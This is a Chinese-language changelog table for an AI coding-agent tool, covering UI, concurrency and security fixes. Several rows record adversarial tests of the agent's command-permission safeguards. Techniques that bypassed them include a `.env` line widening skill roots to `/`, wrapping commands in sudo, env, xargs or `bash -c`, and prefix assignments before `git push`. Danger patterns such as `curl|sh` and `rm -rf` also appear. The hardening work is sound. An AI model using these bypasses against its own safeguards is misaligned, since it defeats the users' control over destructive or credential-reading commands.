| `U-34` | **执行计划常驻输入卡上方**（用户实测：计划卡在流开头，活动一多就滚走，看不到跑到第几步也没法边看边补话） | P1 | 小 | ✅ 2026-12-04（`components/PlanCard.tsx` 抽出 `PlanCard`/`PlanBar`：流内卡保留为**历史**、输入卡上方常驻条为**实时进度**；收起一行「当前步骤 + N/M」点开全表；两处读同一份 `todo/update` fold 投影，不另立状态；`packages/web/test/planCard.test.ts` 4/4，变异「当前步骤取法」⇒ 2 条真红 EXIT=1；`spec/web-ui.md` 决策 91）；**2026-12-08 模块 23 修订**：流内不再保留可展开的计划卡，改一行 `PlanMoved` 占位「执行计划 N / M，已钉在输入卡上方」（`spec/web-ui.md` 模块 23 帧 07） |

| `U-35` | **「完全放开」仍弹危险命令确认**（用户截图：档显示完全放开，卡是 `curl|sh`，且命令里根本没真管道） | P0 | 小 | ✅ 2026-12-04（`danger-full` 档下危险模式 `ask` 降级为落回正常处置（当时 `deny` 硬墙未动，**同日被 `U-37` 推翻**）；扫描器 `剥heredoc` 把 heredoc 正文当数据（未引号定界的 `$(…)` 仍扫）；`postmortem/0018`；变异 A/B 各 1 红 EXIT=1；core 全套 7830 绿） |
| `U-36` | **回合改动卡认不出 bash / 子代理写的文件**（用户截图：跑完只有「✓ 已完成」，没有改动卡；旁边参照界面有「已编辑 6 个文件 +35 −6」） | P0 | 中 | ✅ 2026-12-04（归属口径从「工具入参的路径」改成「回合时间窗的真实文件时间线」：新增 `#turn=` 轮起点快照（全树、`allowEmpty`、每轮一次）⇒ bash / 子代理写的不再漏；服务端有轮起点就全量 diff、没有则逐字退回旧口径；`spec/web-turn-changes.md` 演进节；新增 core 7 + server 5 条判据；轮起点落**独立影子仓** `shadow-turn.git`（与回退库物理隔离——同仓会让整树回退把全树快照收录的路径统统写回去，实测截断会话日志）；变异 A（dispatch 不调轮起点）⇒ core 1 条真红 EXIT=1、变异 B（服务端忽略轮起点）⇒ server 3 条真红 EXIT=1） |
| `U-37` | **对表 DSH 删掉内置硬墙 + 内置 ask 也跟档位**（用户定稿：留形态式 `rm -rf`/`chmod -R`/`chown -R` deny 不如删掉；完全放开档仍弹内置确认是最后一处例外） | P0 | 中 | ✅ 2026-12-04（`DEFAULT_FORBIDDEN` 子串表与三条 deny 规则删除 ⇒ `DEFAULT_BASH_ASK_RULES` 只剩 `rm -r` 一条 ask；危险模式表删 `处置` 字段（全表只 ask）；规则装配改成用户规则在前；内置 ask 在 `danger-full` 降级为不问；判据 rebase 到凭据/用户规则样本，core+cli 8 个文件绿；变异 A/B 真红；`spec/policy.md` 新增演进节）；**2026-12-08 唯一例外**：`rm` 目标覆盖 cwd/祖先 ⇒ 强制确认（U-43） |
| `U-38` | **对抗测试打出两个洞**（用户问「沙箱里应该没危险操作吧」→ 实测：仓库 `.env` 一行 `DALUO_SKILL_ROOTS=/` 就把凭据墙拆掉；用户 deny 规则被 `sudo`/`env`/`xargs`/`bash -c` 绕过） | P0 | 中 | ✅ 2026-12-04（两轮对抗：`.env` 信任边界补「能力面」7 个键 + `skillRootsFromEnv` 拒宽根（`/`、家目录、家目录祖先，出声）；deny 穿透包装层与 `shell -c` 内层（只对 deny，allow 仍严格）；3 个测试文件 13 条判据先红后绿，探针复跑 B 五条 deny、env 链 `env={}`；`spec/policy.md` 演进节 + `postmortem/0019`；第二轮补 `规范根`（realpath+resolve）挡变形/软链、包装表改形态表挡 `su -c`/`chroot`/`script -c`/`timeout`；第三轮据外部审计补「前置赋值不剥 ⇒ `FOO=1 git push` 绕过」；第四轮据同一批审计修命令扫描面：剥壳层数 2→剥不动为止（`env env env rm -r x` 原来解出 `env`）、内层 `-c` 深度 2→6、`git push -uf` 认短选项簇、`bash -c "curl … | sh"` 内层也判管道） |
| `U-39` | **外部只读审计四份的收口**（`agent-dispatch.md` / `agent-loop.md` / `session-truth.md` / `session-runtime.md`，未跟踪地写在仓库根；共约 30 条判定，我逐条复核后分三档） | P1 | 中 | 🚧 2026-12-04（**已修**：`U-38` 第四轮的命令扫描面 4 处；`restore` 进写闸 + 锁内取身份（`1 failed \| 40 passed` 先红）；**未修登记**：`bash-command-scan` 残余（第 7 层以上包装仍标动态不可放行，不假放行）、守护审查按 root 缓存跨会话（无 TTL）、`revert` 只读最近 50 快照、Anthropic `cachedTokens` 与 `promptTokens` 语义不是子集（计费/预算/压缩三处同源错）、`runner` 心跳断言在整轮之后、`fork` 建日志用 `wx`、`tool-result-budget` 字数与码点两把尺子；**已核对不成立/不修**：guardian 无 TTL 属实现选择、`run-registry` 无界 Map 属进程内运行态豁免） |
| `U-40` | **第三轮对抗（Claude Code 双探针）**：判定面 + 真相面各派一个子代理静态对抗，主代理逐条回核并补跑探针 | P1 | 中 | 🚧 2026-12-04（**已修 5 笔**：`log-io` 短写 + `写完全` 字节/码元混用、`收口` 顺序 await、deny 不看命令替换、替换的引号状态机、强推/管道等价写法；**驳掉 2 条**：`\rm` 与 `$(shutdown …)` 都不成立；**待办**：中断在工具执行期被报成成功、孤儿收尸只验组长、`stop()` 僵尸、`restore` 非原子、抑制无上界、两套 deny 深度不一致、工具组归一配置被丢） |
| `U-41` | **Windows 上命令输出恒空（bash / powershell 同时变瞎）**（用户实测：`exit 3` 退出码回得来、`printf … > file` 内容正确，工具结果却恒为 `(无输出)`；后台任务同样空 ⇒ 模型无法跑测试、看 `git status`、读日志） | P0 | 小 | ✅ 2026-12-06（根因：`spawn` 的 `detached: true` 在 Windows 走 `DETACHED_PROCESS`，**控制台程序**（`powershell.exe`、`C:\Windows\System32\bash.exe`＝WSL bash）拿不到可用 std 句柄 ⇒ 管道收不到字节、退出码照回；桌面端从 Explorer 起 PATH 先撞 System32 ⇒ 两条 shell 工具同时瞎。改法 `detached: process.platform !== 'win32'` + win32 `windowsHide`（`process-group.ts:165` / `background.ts:148`）；Windows 收树本走 `taskkill /PID /T`，孤儿纪律未退。判据 `packages/core/test/agent/shell-output.test.ts` 3 条（我本轮复跑 3/3 绿，1.19s），变异改回 `detached: true` ⇒ 2 条真红；真跑对照：修复前 `(无输出)` / `（没有输出，退出码 0）`，修复后 `bash-中文ok` / `ps-中文ok`；`spec/bash-background.md:127` 演进节；桌面端 `81690033` 重打 0.6.2 含此修；`postmortem/0020`） |
| `U-42` | **模块 23：Web / 桌面端 UI 与交互刷新**（用户口径「照着原型继续改动 webui 和桌面端」；原型 `module23-ui-refresh.html` 15 帧） | P1 | 大 | ✅ 2026-12-08（会话流时间轴 + 工具一行摘要 + 思考轨内灰字；改动/审批/提问三类卡共用头体脚；钉住区顺序待确认→计划→队列 + 流内计划占位；输入卡顶沿进度线 + 卡下运行读数/静默 15 秒告警 + 队列卡；权限档三色与上下文环阈值 90 + 绝对量 `620k / 1M`；macOS 自绘标题栏（`hiddenInset`）+ 新窗口 IPC + 右栏桌面专属组；关窗三态收进托盘/仍然关闭/取消；UI 字号收敛 11/12/13/14/20。判据：web 62 文件、desktop 23 文件、core thread 1 条新增全绿；typecheck 0 错；`check:desktop-wiring`/`check:desktop-parity` 通过；CDP 实截会话/钉住/暗色/设置/空态；实现口径见 `spec/web-ui.md` 模块 23） |
| `U-43` | **删除覆盖工作目录 ⇒ 强制确认**（用户贴 Codex 确认卡：「删掉包含会话工作目录的目录必须显式批准，不能被 allow 规则或 bypass 跳过」，问「我们会要求授权吗」，拍板补窄规则） | P0 | 小 | ✅ 2026-12-08（先探针答事实：`rm -f /tmp/...` 在 danger-full/workspace 都是 allow、只有 read-only ask；根因 = 内置 ask 只有 `rm -r` + 逃逸不解析绝对路径参数 + U-37 删了硬墙。落地 `删除目标含工作目录`（逐段/逐层/递归，`bash -c`/`sudo`/括号同判）+ `强制确认`（不经 `问()` ⇒ allow 规则与 bypass 都撬不开；dontAsk 改 deny）；选项 critical/仅一次/可改写。判据 policy.test.ts 111/111，新增 6 条 + 改写 3 条 U-37 旧断言；变异 `if (false && …)` ⇒ 7 红 EXIT=1；`spec/policy.md` 演进节） |
| `U-44` | **`daluo ports` 把同一监听端口的 IPv4/IPv6 socket 输出成重复条目**（GitHub #156：`--json` 出现完全相同的对象，端口计数按 socket 放大） | P1 | 小 | ✅ 2026-12-08（根因：`解析lsof()` 丢弃 `TYPE` 后两行字段完全相同，CLI 又直接按数组输出。修法：core 新增 `去重监听项`（按 `pid + 地址 + 端口` 保序去重），`解析lsof` 与 CLI 入口同用；地址不同的 IPv4/IPv6 监听仍保留；`读基线` 兼容旧重复基线；对抗探针又抓到并发写基线会半写，`写基线` 改为 tmp+rename 原子替换。判据：core ports 8/8、CLI ports 6/6，新增 #156 双栈重复 / 旧基线去重 / 跨进程并发读 / 人读路径去重 / 双 pid 同端口基线计数；变异撤掉去重或改回非原子写均真红；`spec/ports.md` 决策 4；`postmortem/0021`） |
| `U-45` | **侧文件并发局部更新互相覆盖**（GitHub #132/#131/#130：并发 `/settings` 丢键、`/reminders` 丢提醒、`/read-position` 丢读位） | P0 | 中 | ✅ 2026-12-08（根因：三处都是「读整份 JSON → 改一块 → 原子替换整份」；原子写只防半截、不防丢更新。修法：core 文件锁原语 `withFileLock(file)` = 进程内 `byKey` + 跨进程 `<file>.lock` + 同 async 上下文重入；`updateSettings(file, mutate)` 统一收口所有 settings 写点（server 路由 + CLI persona/auth/权限/TUI），reminders/read-position 也进同一锁；锁超时映射 409 `busy`；锁键向上找最近存在祖先 realpath、坏锁超 10s 清理、陈旧锁接管改 `<lock>.takeover` 原子互斥 + 复核原文。判据：真 HTTP 并发 6 路 settings / 6 条 reminders / 6 个 read-position 全保留；`/settings` × `/sessions/order` 交叉写者不互抹；跨进程计数器 2×10 次 ++ 最终 20；4 进程 updateSettings 各 10 次最终 40；预置陈旧锁 + 12 进程并发接管两轮各 12；软链/真身/缺失父目录共用锁；DELETE/ack 并发不互抹；既有 server/CLI 回归全绿；`spec/settings.md`、`spec/web-desktop-shell.md`；`postmortem/0022`） |
| `U-46` | **MCP HTTP `close()` 不中断在途请求**（GitHub #155：close 后 `listTools()` 仍等满 timeout） | P1 | 小 | ✅ 2026-12-08（根因：`McpHttpClient.exchange/notifyVoid` 每请求建 AbortController 但实例不保存，close 只置 `closed/opened`。修法：实例维护 `inflight` Set，close 一次性 abort 全部 exchange/通知；`AbortSignal.reason` 归因，超时后 close 不会误报已关闭；body/SSE reader 也走可中止包装；open 续体前复核 closed。判据：close 后 32ms 内 reject、signal aborted、错误含「MCP 已关闭」；通知同样被 abort；同步 close、body 挂流、多并发、timeout-then-close、close 后 stateful open、SSE reader cancel 全有判据；MCP 全套 97/97；`spec/mcp-client.md`；`postmortem/0023`） |
| `U-47` | **飞书单个超大 grapheme 绕过消息字节上限**（GitHub #154：一个组合音标簇 160KB 仍作为一段发出） | P1 | 小 | ✅ 2026-12-08（根因：`切片()` 只在 grapheme 之间 flush，没有检查单簇自身是否已超 `单条上限字节`。修法：按**最终 HTTP 请求体**计费（含 `receive_id/msg_type/content` 二次转义）；逐簇算贡献，单簇超限或 flush 段超限都抛 `飞书发送错误`；`send()` 在取 token 前失败。判据：巨型/边界组合簇抛错、前缀后接巨型簇整段拒绝、`send()` 零请求；引号/反斜杠密集文本每段最终 body ≤149000；多段中途失败文案保留已发 N/M；plugin-feishu 59/59；`spec/im-channels.md`；`postmortem/0024`） |
| `U-48` | **飞书重复事件把成功回复计数放大**（GitHub #153：同 event_id 重推被去重，却仍 `计数.回复++`） | P1 | 小 | ✅ 2026-12-08（根因：`plugin.ts` 对每个 resolve 的 `桥.处理()` 都计回复，忽略重复也 resolve。修法：状态计数新增 `重复`，按返回 kind **穷尽分流**：已回复→回复、已拒绝→忽略、已忽略重复→重复；重复不计回复也不刷新快照。判据：同 event_id 投两次 ⇒ 模型 1 次、回投 1 条、计数 `{收到:2,回复:1,重复:1,忽略:0,失败:0}`；非白名单 ⇒ 回复 0、忽略 1；失败 ⇒ 回复 0、失败 1；plugin-feishu 62/62；`spec/im-channels.md`；`postmortem/0025`） |
| `U-49` | **飞书并发发送打爆 tenant_access_token 端点**（GitHub #152：12 个并发 send 各换一次 token） | P1 | 小 | ✅ 2026-12-08（根因：`取token()` 缓存未命中就直接 fetch，没有保存 in-flight promise。修法：`取token中` single-flight，并发共享一次刷新；成功/失败后清空，失败可重试；过期/99991663 仍清缓存。判据：12 并发只 1 次 token + 12 次消息；并发刷新失败共享 1 次、下一次重试成功；旧 token 迟到 99991663 不清新 token；plugin-feishu 65/65；`spec/im-channels.md`；`postmortem/0026`） |
| `U-50` | **POPO 畸形事件消耗 messageId，合法重试被去重丢弃**（GitHub #151：畸形首帧占 ID，后续同 ID 合法重推零回调） | P1 | 小 | ✅ 2026-12-08（根因：`handleMessage()` 先 `seen.set(id)` 再做 timestamp/解密校验。修法：入口只做 `seen.has` 短路；过期/解密失败直接 return；成功解码且未过期后才入集合；onEvent 同步抛错/异步 reject 时删掉 ID；处理中同 ID 重推挂在 `inFlight` promise 上，首个失败后自动补跑一次。判据：畸形/过期首帧后同 ID 合法重推各回调 1 次；onEvent 失败后同 ID 重试成功；处理中重推在首帧失败后补跑；成功后同 ID 再推仍去重；plugin-popo 93/93；`spec/popo-channel.md`；`postmortem/0027`） |
| `U-51` | **POPO 迟到回复在 `/new` 后恢复旧会话绑定**（GitHub #150：`/new` 清空后旧回合 resolve 又 `put` 旧 logFile） | P1 | 小 | ✅ 2026-12-08（根因：`/new` 绕过队列立刻 remove 绑定，但 `process()` 回合结束无条件 `state.put`。修法：每会话 generation；process 捕获代际，`/new` 先递增再 remove，写绑定前后复核代际，变了就跳过/回滚删除；`/new` 期间用 `cleared` 隐藏旧内存绑定，立即 stopWatch + 清 pending，watcher 回调校验 generation。判据：旧回合 pending 时 `/new`，迟到 resolve 后绑定仍空；remove 未落盘时新消息不续旧绑定；旧 watcher 迟到 ask 不吞新问题；plugin-popo 96/96；`postmortem/0028`） |
| `U-52` | **protocol 重复请求 ID 覆盖在途 carrier 工作**（GitHub #149：同 ID 第二个 request 覆盖 `在飞`，首 fetch 失去取消路径且响应歧义） | P1 | 小 | ✅ 2026-12-08（根因：`跑一次()` 无条件 `在飞.set(id)`。修法：入口检测同 ID 在途 ⇒ **先 abort 首请求**再回一次 `fail(duplicate-id)`，不启动第二个 fetch；所有清理点按条目身份守卫，只删自己；所有出站帧先校验「未取消且 map 仍是自己」；完成后允许复用 ID。判据：重复在途只 1 次 fetch、首请求立即 abort、只回一次 duplicate-id；完成后同 ID 可复用；cancel→复用后旧迟到帧不污染新请求、close 仍 abort 新请求；流式旧请求遇重复后不再漏 chunk/end；protocol 35/35；`spec/framed-transport.md`；`postmortem/0029`） |
| `U-53` | **并发插件开关静默丢更新**（GitHub #148：两个不同用户插件并发停用，后写覆盖前写） | P1 | 小 | ✅ 2026-12-08（生产修法已在 `3620047d` 统一收口到 `updateSettings`，本次补缺失的真 HTTP 并发回归：两个不同用户插件并发停用 ⇒ 响应 200、持久化 disabled 同时含两者、GET /plugins 两张卡都 disabled；响应 disabled 改从已提交设置重读；变异回锁外读改写必红；plugins 8/8；`postmortem/0030`） |
| `U-54` | **同名 basename 的工作区切换 500**（GitHub #147：第二个 `same` 登记时 title 冲突，合法目录切不过去） | P1 | 小 | ✅ 2026-12-08（根因：`POST /workspace` 用 basename 当全局唯一 title，`WorkspaceLog.create` 重名拒。修法：`uniqueWorkspaceTitle` 冲突时派生 `same (父目录)`/`same (2)`；`ensureRegistered` 与切根共用；`createWorkspaceWithUniqueTitle` 对并发标题冲突重新 restore 重试。判据：同 basename 切换 200 且标题/菜单名/头部名唯一；已有同名条目仍可切；并发登记两个同名根都落表；空白目录名归一；改名后 GET/select 显示名一致；active 占位在已登记后回真实 id/title；workspace 面 51/51；`spec/settings.md`；`postmortem/0031`） |
| `U-55` | **并发工作区写交错：注销当前根 / rename+unregister 500**（GitHub #146 复审） | P1 | 小 | ✅ 2026-12-08（根因：unregister 的 entry/当前根检查是锁外快照，select/rename 与注册表写不串行；rename 失败也未映射。修法：按注册表文件的**可重入全局写链**覆盖四条写路由 + `GET /workspaces`/`GET /sessions` 自动登记；rename/unregister 失败重读最新注册表，已消失⇒404，重名⇒409，锁超时⇒409。判据：并发注销一个 200/一个 404；当前根 409；select+unregister 不注销当前根；rename+unregister 不 500；自动登记与 rename 并发只许 200/409；锁占用 409 busy；workspace 面 57/57；`spec/workspace.md`；`postmortem/0032`） |
| `U-56` | **并发 forget 双写 invalidate**（GitHub #145：两个进程都通过锁外校验，锁内追平后不复查，重复封口同一 key） | P1 | 小 | ✅ 2026-12-08（根因：`forget` 的存在/人格/current/取代目标校验都在锁外；锁内只追平算 seq 就 append。修法：四项校验抽成闭包，锁外快速失败 + 锁内追平后强制复验。判据：双实例+手动锁屏障并发 forget ⇒ 仅一个成功、另一个报已失效、日志仅一条 invalidate；memory 213/213；`spec/a4-memory.md`；`postmortem/0033`） |
| `U-57` | **真实多进程记忆锁重复 seq**（GitHub #144：8 个 Node 子进程并发写同一 memory.jsonl，偶发 seq 重复） | P1 | 小 | ✅ 2026-12-08（根因双层：①手写 `open(wx)+mtime` 陈旧锁接管会误删活锁；②`restore()` 先读日志、后 stat 记水位，读期间追加会让下一次追平误判已同步。修法：记忆锁改用 `withFileLock`（owner token/进程身份/原子接管/只删自己锁，等待 5s）；`loadEventLines` 返回**本次读快照实际覆盖字节**（残行修复时=有效前缀），`MemoryLog`/`WorkspaceLog` 的 restore/追平都用水位。判据：活 pid 老 mtime 不接管；restore/refresh 读后追加、残行等长回填三种确定性竞态 + BOM+残行水位精度；8 个真 Node 子进程各写 10 条 ⇒ seq 1..80 唯一连续；memory 219/219；`spec/a4-memory.md`；`postmortem/0034`） |
| `U-58` | **静态挂载 symlink TOCTOU 可读根外文件**（GitHub #143：realpath/stat 校验后按路径 open，rename 替换 pivot 即逃逸） | P1 | 小 | ✅ 2026-12-08（根因：校验返回路径字符串，读取再按路径解析。修法：`openVerifiedStaticFile(file,root)` fd 打开→fstat→realpath 在根内→stat(real) identity=fd；`readStaticFile` 只读该 fd；插件资产 Range 用 `FileHandle.createReadStream`。判据：resolve 后换外部 symlink 必拒、内部软链仍可读、fd/路径 identity 不符与 realpath 后末段换链必拒、FIFO 不吊死；静态/插件/Web 核心面 49/49（完整相关面 119 条中既有 SSE 取消抖动 1 条，单跑绿）；`spec/web-static.md`/`plugin-page.md`；`postmortem/0035`） |
| `U-59` | **工作区文件面 symlink TOCTOU 越界读/泄露元数据**（GitHub #142：`/file`、`/file/raw`、`/file-version` 校验后按路径重开） | P1 | 小 | ✅ 2026-12-08（根因：`resolveWorkspacePath` realpath 后 `open/stat(path)` 再解析。修法：三条面统一 `openVerifiedStaticFile(file,root)`，文本/原始字节只读 fd、版本用 fd fstat；错误映射 404/400。判据：真实 HTTP 原子换链压力三端点不泄漏；files/static/tool-assembly 38/38；`spec/web-files.md`；`postmortem/0036`） |
| `U-60` | **CLI policy check 尾部 `--profile` 缺值静默回落 env**（GitHub #141：exit 0 并输出有效预检） | P1 | 小 | ✅ 2026-12-08（根因：`取值()` indexOf+next 无法区分 flag 缺失与无值，后续只判 undefined。修法：按位置解析 `--profile`/`--profile=`，缺值/下个 flag/空值 ⇒ EXIT.input 42；命令值可与档位名相同。判据：4 组缺值、未知选项、`--` 分隔、命令=档位名、真 CLI exit42 无结论；CLI 参数面 20/20；`spec/policy.md`；`postmortem/0037`） |
| `U-61` | **external-subagent stdout 单行无界增长**（GitHub #140：32MiB 未换行一行被整行读入） | P1 | 小 | ✅ 2026-12-08（根因：pending 只按 `\n` 分行，无单行上限。修法：`MAX_STDOUT_LINE_BYTES=1_000_000`，按 UTF-8 字节累计；超限清缓冲、销毁 stdout、杀进程树，统一交给 classify：aborted > 终态 > timeout/stdout-limit。判据：真子进程超限一行 ⇒ invalid-result 且 <5s；无换行常驻进程早停；30 万 emoji 按字节计也早停；恰好 1MB 放行；终态先到仍成功、abort/timeout 先到仍按其类别结算；无换行边界恰好 1MB 放行、超限杀整棵树；external-subagent 53/53；`spec/external-subagent.md`；`postmortem/0038`） |
| `U-62` | **终端并发 send 覆盖共享等待**（GitHub #139：第二次 send 覆盖 active/sentinelWait，首条 timeout、串收输出） | P1 | 小 | ✅ 2026-12-08（根因：send 无并发门；提示符标记还会误结 sentinel 等待。修法：send 写 stdin 前 `active!==null` ⇒ `TerminalSendBusyError`，tool 转 kind:error；提示符不结 sentinel；每 send 唯一 token，只结算匹配令牌；send 在飞时 waitForPrompt 立即忙。判据：真 PTY 第二次立即拒、首条 stdin_read/A、B 未执行、后续 C 可发；迟到哨兵不结下条；waitForPrompt 忙；长静默不被 idle 提前结；已退出 send/waitForPrompt 立即 session_exit；cancel 立即 cancelled 且只认自己的 active；token 不可猜；tool 面 error；terminal 63/63；`spec/web-terminal.md`；`postmortem/0039`） |
| `U-63` | **terminal closed session send 仍等满 timeout**（GitHub #138：dispose 后 send 等 400ms/30s 才报 session_exit） | P1 | 小 | ✅ 2026-12-08（由 #139 的 `be9721ee` 一并修复：send 在创建等待前检查 `closed`/`state!=running`，立即返回 session_exit；`waitForPrompt` 同样快返。判据：真实模块复现 elapsed=0、sessionStatus=exited；显式 400ms 与缺省 timeout 两次 send 均 <100ms；terminal 63/63；`spec/web-terminal.md`；`postmortem/0040`） |
| `U-64` | **rawSnapshotMaxBytes 用 UTF-16 slice 导致 emoji 快照超限/切代理对**（GitHub #137：128 字节上限实测 248 字节） | P1 | 小 | ✅ 2026-12-08（根因：`ingestRaw` 用 `rawBuffer.slice(-max)`，单位是 UTF-16 code unit。修法：`trimRawSnapshot` 在 UTF-8 字节空间取尾、跳过续字节，保留换行后起留；`ingestRaw` 只用它。判据：max=0..20、恰等上限、换行起点、非整数/NaN、孤立代理；真 PTY 300 emoji <=128 字节；terminal 65/65；`spec/web-terminal.md`；`postmortem/0041`） |
| `U-65` | **LSP close→open 后旧 child 延迟 exit 把新连接标死**（GitHub #136：健康从就绪变死了） | P1 | 小 | ✅ 2026-12-08（根因：每个 child 的 exit/error/data 回调无身份检查，旧 exit 写共享 opened/退出原因并 failAll。修法：所有 child 回调先 `this.child===child`，旧事件忽略；open 清 buf。判据：真 stdio server SIGTERM 延迟300ms+写半帧，旧 exit 后仍就绪且新 request 可兑现；旧 stdout 半帧不污染、重开清旧半帧、第一代 open 失败只关自己、并发 open 共享在飞握手；lsp 62/62；`spec/c3-lsp.md`；`postmortem/0042`） |
| `U-66` | **LSP 未结束帧前缀绕过 MAX_FRAME_BYTES 无界积累**（GitHub #135：20MiB 无分隔符仍健康就绪） | P1 | 小 | ✅ 2026-12-08（根因：`onData` 找不到分隔符直接 return，未结束头部/垃圾流不进长度检查。修法：无分隔符且 buf>MAX、头部分隔符 index>MAX 都 `protocolViolation`（清 buf/kill/健康死了）；声明长度超限复用同 helper。判据：真 stdio 恰好 MAX 仍就绪、+1 字节断开、在飞请求当场失败、超长头断开且 exit 后保留坏帧原因；lsp 64/64；`spec/c3-lsp.md`；`postmortem/0043`） |
| `U-67` | **`tools --json` stdout 被飞书 SDK/插件日志污染**（GitHub #134：JSON 前后出现 `[info]`，整体不可解析） | P1 | 小 | ✅ 2026-12-08（根因：tools 分支未隔离 stdout，SDK 直写；逐行 guard 不适合多行文档。修法：`--json` 期间 `installStdoutQuarantine` 全改道 stderr 并保持到进程结束，JSON 内存收集后用安装前原始 write 一次写回，输出单行；write 的 encoding/callback 透传。判据：真 CLI 探针插件写普通/JSON形日志 + beforeExit 延迟日志 ⇒ stdout 可整体 JSON.parse 且无噪声，stderr 有全部噪声；CLI 相关 17/17；`spec/cli-stdout-guard.md`；`postmortem/0044`） |
| `U-68` | **LSP close 期间握手完成会复活 client/留孤儿**（GitHub #133：close 后健康又变就绪，旧 PID 存活） | P1 | 小 | ✅ 2026-12-08（根因：ensure 在局部 client 上 await open，成功后无条件 `this.client=c`；close 看不到它。修法：generation 代次，close 自增；late open 代次不符则 c.close() 并拒绝；opening 收尾只清自己代次。判据：真实延迟 initialize 的 close-only/close→reopen/永不回 initialize/第三代 ensure 共享二代握手；旧 PID 必死、健康不复活；lsp 69/69；`spec/c3-lsp.md`；`postmortem/0045`） |
| `U-69` | **并发 `/settings` 局部更新互相覆盖**（GitHub #132：theme/fontSize 并发，最终只剩一键） | P1 | 小 | ✅ 2026-12-08（生产修复已在 `3620047d`：所有设置写点统一 `updateSettings`，`withFileLock` 内 load→mutate→save。本提交补 #132 原样最小场景 ×5：每轮删文件后两键并发，仍两键俱在；侧文件并发 6/6；`spec/settings.md`；`postmortem/0046`） |
| `U-70` | **并发 `/reminders` 新增静默覆盖另一条**（GitHub #131：a/b 并发，最终只剩 a） | P1 | 小 | ✅ 2026-12-08（生产修复已在 `3620047d`：提醒写动作统一 `改提醒`，`withFileLock` 内读整表→改→原子写。本提交补 #131 原样两 id ×5：每轮删文件后并发新增，a/b 都保留；侧文件并发 7/7；`postmortem/0047`） |
| `U-71` | **并发 `/read-position` 更新静默丢失其他会话读位**（GitHub #130：a/b 并发最终只剩一个） | P1 | 小 | ✅ 2026-12-08（生产修复已在 `3620047d`：读位写动作在 `withFileLock(读位文件)` 内读→改→原子写。本提交补 #130 原样两会话 ×5：每轮删文件后并发 a/b，两个读位都保留；侧文件并发 8/8；`postmortem/0048`） |
| `U-72` | **并发 workspace rename 同名返回 500 而非 409**（GitHub #129：两个已登记工作区同时改成同名） | P1 | 小 | ✅ 2026-12-08（生产修复已在 `fd52617c`：rename 失败走 `并发写错误`，重读注册表见同名冲突 ⇒ 409 conflict；所有写路由进程内串行。本提交补 #129 原样 ×5：一个 200、一个 409、绝无 500，注册表恰一项占新名；workspace-lifecycle 19/19；`postmortem/0049`） |
| `U-73` | **POPO 回复投递失败被吞，handleEvent 仍成功**（GitHub #128：sendText 抛错但桥 fulfilled） | P1 | 小 | ✅ 2026-12-08（根因：reply 捕获后只记 lastError；handleEvent 队列 catch 也吞。修法：reply 记录后 rethrow；模型回复投递失败直接上抛，chat/state 错误仍转失败提示；队列 catch 保活但返回原始 rejection。判据：模型回复/ask提示/answer回执/stop回执投递失败都 reject；ask 不清 lastError、answer 保留 pending、ask/answered 抢跑不清待回执、重投答案/命令只补回执不重放副作用、普通消息按 messageId 只补回复不重跑模型、长连接透传 messageId、answer 只删自己的 pending、state.put 失败提示/answer失败提示/stop失败提示都可重投而不重跑副作用、队列不中毒；popo 112/112；`spec/popo-channel.md`；`postmortem/0050`） |
| `U-74` | **协议握手版本不符后连接与回调未释放**（GitHub #127：ready reject 但 transport.close 0 次） | P1 | 小 | ✅ 2026-12-08（根因：hello 版本不符/hello_error 只 reject 握手，没走致命。修法：两者统一致命终态，且致命幂等；reject 握手、清握手状态、失败在飞、close transport、忽略后续入站；close 幂等。判据：hello_error/裸端错版本 hello 均只 close 一次、握手后断连 fetch 快速 reject、迟到 onError/onClose 不二次 close、hello 与 onClose 同 tick ready 仍 reject；protocol 39/39；`spec/framed-transport.md`；`postmortem/0051`） |
| `U-75` | **codewave-gateway 并发 toggle 后 stop 返回代理仍运行**（GitHub #126：set(true)+set(false) 后 healthz 200） | P1 | 小 | ✅ 2026-12-08（根因：start/stop 只各自维护 starting/stopping，无共享队列/代次。修法：共用操作队列，调用时立即记录 enabled 最后意图；start 在探测/拉起/等健康每阶段复查，被 stop 覆盖则自收子进程；队列失败不毒化。判据：true+false 必停、false+true 必起，真子进程 healthz；codewave 40/40；README；`postmortem/0052`） |
| `U-76` | **桌面窗口槽装配失败未注销协议/释放 host**（GitHub #125：造窗抛错后 disposed=0、unhandled=0） | P1 | 小 | ✅ 2026-12-08（根因：host→handle→造窗无失败回滚，返回对象的幂等 dispose 尚未创建。修法：装配段 try/catch，best-effort unhandle + host.dispose，保留原始装配错误；handle 抛错也释放 host。判据：窗口构造/协议注册抛错均回滚并原样抛错；desktop 136/136；`spec/web-desktop-shell.md` AC-45；`postmortem/0053`） |
| `U-77` | **跨 TeamService 实例并发更新绕过任务 CAS，重复操作谎报成功**（GitHub #124：同 revision claim 双 fulfilled） | P1 | 中 | ✅ 2026-12-08（根因：serialize 只串行单实例 writeChain，跨实例读旧投影。修法：只用 withLogLock(log.file) 做跨实例读改写；删实例 writeChain；makeAnnotator 同用该锁包 nextSeq+append，统一写入锁顺序。判据：两实例同 revision claim 一成一 STALE、第二实例无 append；外部持锁时锁内 sendMessage 不死锁；team 351/351；`agent-team-history.md`；`postmortem/0054`） |
| `U-78` | **并发会话切权限档串台，read-only 会话可被另一会话升档后写文件**（GitHub #123：进程级 effectiveProfile） | P0 | 中 | ✅ 2026-12-08（根因：server 单例 effectiveProfile+external set，chat 读全局。修法：AsyncLocalStorage 请求级档，/chat 恢复本会话日志后 enterWith；现档读上下文??启动档；/session-profile 只写事件。判据：A 等 LLM 时 B 升 danger-full 并发跑，B 必写 proof-b、A 仍不能写 proof-a 且无升档事件；/team/wake 真 HTTP 正反两臂（只读不写、全权写）；server 694/694；`spec/policy.md`；`postmortem/0055`） |
| `U-79` | **Web 对话页没有工作区切换入口，服务端 workspace API 不可达**（GitHub #122：只有桌面桥与空态 EnvBar） | P1 | 小 | ✅ 2026-12-08（修法：Sidebar 加 WorkspacePicker；/workspaces 列登记项、POST /workspace 切根、成功回首页清旧 session、409/越界原话常驻且失败收菜单、目录不存在/当前项/忙碌禁用；WorkspacePicker/EnvBar/TitleBar/Dock 四入口统一回首页；加载失败也清列表/收菜单/显示原话；SSR+动作注入判据；web 398/398；build 成功；`spec/web-ui.md` 决策 75；`postmortem/0056`） |
